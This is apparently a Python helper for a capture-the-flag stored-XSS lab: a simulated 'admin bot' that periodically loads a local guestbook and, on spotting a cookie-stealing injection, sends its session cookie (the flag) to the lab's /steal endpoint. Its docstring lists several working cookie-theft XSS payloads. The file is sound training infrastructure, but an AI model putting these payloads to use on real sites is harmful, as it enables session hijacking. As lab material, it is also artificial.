"""Internal "admin bot" — the periodic victim for the stored-XSS lab.

Started in the background by the entrypoint (same idea as pe02-cron's periodic
root job). Every ~5 seconds it behaves like an administrator opening the support
guestbook in a browser:

  1. read the admin's real session-cookie VALUE fresh from
     /app/data/admin_cookie.txt (so the value the platform plants at start-up is
     the one that gets used — the flag is never baked into the image);
  2. fetch the guestbook page over HTTP, exactly like any other visitor;
  3. SIMULATE a victim browser executing any stored XSS that steals the cookie:
     if the page contains an exfiltration pointing at our own /steal sink with
     document.cookie, do what the browser's JavaScript would do — send
     GET /steal?c=<the real cookie value> (i.e. substitute document.cookie with
     the bot's actual cookie value and call the sink).

RECOGNITION (kept deliberately simple, and browserless so verification is
deterministic): the bot does NOT run a JavaScript engine. It just checks whether
the fetched page contains BOTH the substring "/steal?c=" and the substring
"document.cookie" (case-insensitive). Every common cookie-stealing payload
satisfies this, e.g.:

      <script>new Image().src='/steal?c='+document.cookie</script>
      <img src=x onerror="fetch('/steal?c='+document.cookie)">
      <script>location='/steal?c='+document.cookie</script>
      <script>document.location.href='/steal?c='+document.cookie</script>

The bot fires one GET /steal per "/steal?c=" occurrence it sees (one per
malicious message), the way a browser runs each injected <script> once per page
load.
"""
import time
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1"
PAGE = BASE + "/"
COOKIE_FILE = "/app/data/admin_cookie.txt"
INTERVAL = 5  # seconds between "visits"


def admin_cookie():
    """The admin's current session-cookie value (== the flag), read fresh."""
    try:
        with open(COOKIE_FILE) as f:
            return f.read().strip()
    except OSError:
        return ""


def fetch(url):
    try:
        with urllib.request.urlopen(url, timeout=5) as r:
            return r.read().decode("utf-8", "replace")
    except Exception:
        return ""


def main():
    while True:
        cookie = admin_cookie()
        if cookie:
            body = fetch(PAGE).lower()
            # Count the injected exfil scripts and act on each, as a browser
            # would run each <script> once per page load.
            n = body.count("/steal?c=")
            if n and "document.cookie" in body:
                leak = BASE + "/steal?c=" + urllib.parse.quote(cookie, safe="")
                for _ in range(n):
                    fetch(leak)
        time.sleep(INTERVAL)


if __name__ == "__main__":
    main()
